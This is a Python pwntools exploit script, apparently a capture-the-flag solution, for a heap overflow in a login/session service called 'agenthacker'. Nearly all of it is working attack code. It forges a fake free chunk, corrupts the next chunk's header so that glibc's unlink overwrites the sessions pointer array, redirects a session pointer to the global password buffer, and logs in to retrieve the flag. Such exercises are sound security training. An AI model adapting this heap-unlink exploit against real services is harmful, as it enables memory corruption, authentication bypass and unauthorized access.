#!/usr/bin/env python3
"""
Task II-2: agenthacker — Heap unsafe unlink exploit

Vulnerability: inputPassword() has no bounds check on the write index,
allowing overflow into the next heap chunk's metadata.

Strategy:
  1. Alloc session 0 (buf0) and session 1 (buf1), each malloc(4096).
  2. Overflow session 0 to:
       - Plant a fake free chunk at buf0 with fd/bk pointing near sessions[]
       - Corrupt session 1's chunk header: prev_size=0x1000, PREV_INUSE=0
  3. Free session 1 → glibc backward-consolidates, unlinks fake chunk →
       sessions[0] = sessions_addr - 24
  4. modifyPassword(0, 3, password_addr) → writes through the shifted pointer
       to overwrite sessions[0] = &password[]
  5. login(0) → memcmp(password, password, 4096) == 0 → FLAG
"""

import sys
from pwn import *

# Binary addresses (not PIE, statically linked)
PASSWORD_ADDR = 0x4CDB20   # global int password[1024]
SESSIONS_ADDR = 0x4CEB20   # global char* sessions[16]
BUFFER_SIZE   = 4096


def open_session(p):
    p.sendlineafter(b'> ', b'1')
    line = p.recvline()
    return int(line.split(b': ')[1].strip())


def input_password_raw(p, sid, data):
    p.sendlineafter(b'> ', b'2')
    p.sendlineafter(b'> ', str(sid).encode())
    p.recvuntil(b'> ')
    p.send(data + b'\n')


def modify_password(p, sid, pos, val):
    p.sendlineafter(b'> ', b'3')
    p.sendlineafter(b'> ', str(sid).encode())
    p.sendlineafter(b'> ', f'{pos} {val}'.encode())


def close_session(p, sid):
    p.sendlineafter(b'> ', b'4')
    p.sendlineafter(b'> ', str(sid).encode())


def login(p, sid):
    p.sendlineafter(b'> ', b'5')
    p.sendlineafter(b'> ', str(sid).encode())


def main():
    if len(sys.argv) != 3:
        print(f"Usage: {sys.argv[0]} <host> <port>")
        sys.exit(1)

    host, port = sys.argv[1], int(sys.argv[2])
    p = remote(host, port)

    # 1. Allocate two sessions
    s0 = open_session(p)
    s1 = open_session(p)
    log.info(f"Sessions: {s0}, {s1}")

    # 2. Send overflow payload that:
    #    [0  .. 7 ] fake chunk prev_size = 0
    #    [8  ..15 ] fake chunk size      = 0x1000  (no flags)
    #    [16 ..23 ] fake fd = sessions_addr - 24   (safe-unlink bypass)
    #    [24 ..31 ] fake bk = sessions_addr - 16
    #    [32..4095] padding
    #    [4096..4103] session-1 prev_size = 0x1000
    #    [4104..4111] session-1 size      = 0x1010  (PREV_INUSE cleared)
    fd = SESSIONS_ADDR - 24   # 0x4ceb08
    bk = SESSIONS_ADDR - 16   # 0x4ceb10

    payload  = p64(0)           # fake prev_size
    payload += p64(0x1000)      # fake size (= BUFFER_SIZE, no PREV_INUSE)
    payload += p64(fd)          # fake fd
    payload += p64(bk)          # fake bk
    payload += p64(0)           # fake fd_nextsize = NULL (skip large-bin unlink)
    payload += p64(0)           # fake bk_nextsize = NULL
    payload += b'A' * (BUFFER_SIZE - 48)
    payload += p64(0x1000)      # session-1 prev_size  (= distance to fake chunk)
    payload += p64(0x1010)      # session-1 size       (PREV_INUSE = 0)

    input_password_raw(p, s0, payload)
    log.info("Overflow sent")

    # 3. Free session 1 → triggers unsafe unlink → sessions[0] = sessions_addr-24
    close_session(p, s1)
    log.info("Session 1 freed, unlink triggered")

    # 4. Write password_addr into sessions[0]
    #    sessions[0] now = sessions_addr - 24
    #    pos 3  →  (sessions_addr-24) + 3*8 = sessions_addr  →  sessions[0]
    modify_password(p, s0, 3, PASSWORD_ADDR)
    log.info(f"sessions[0] redirected to password[] @ {hex(PASSWORD_ADDR)}")

    # 5. Login: memcmp(password, password, 4096) == 0 → FLAG
    login(p, s0)

    flag = p.recvline().decode().strip()
    print(flag)
    p.close()


if __name__ == '__main__':
    main()
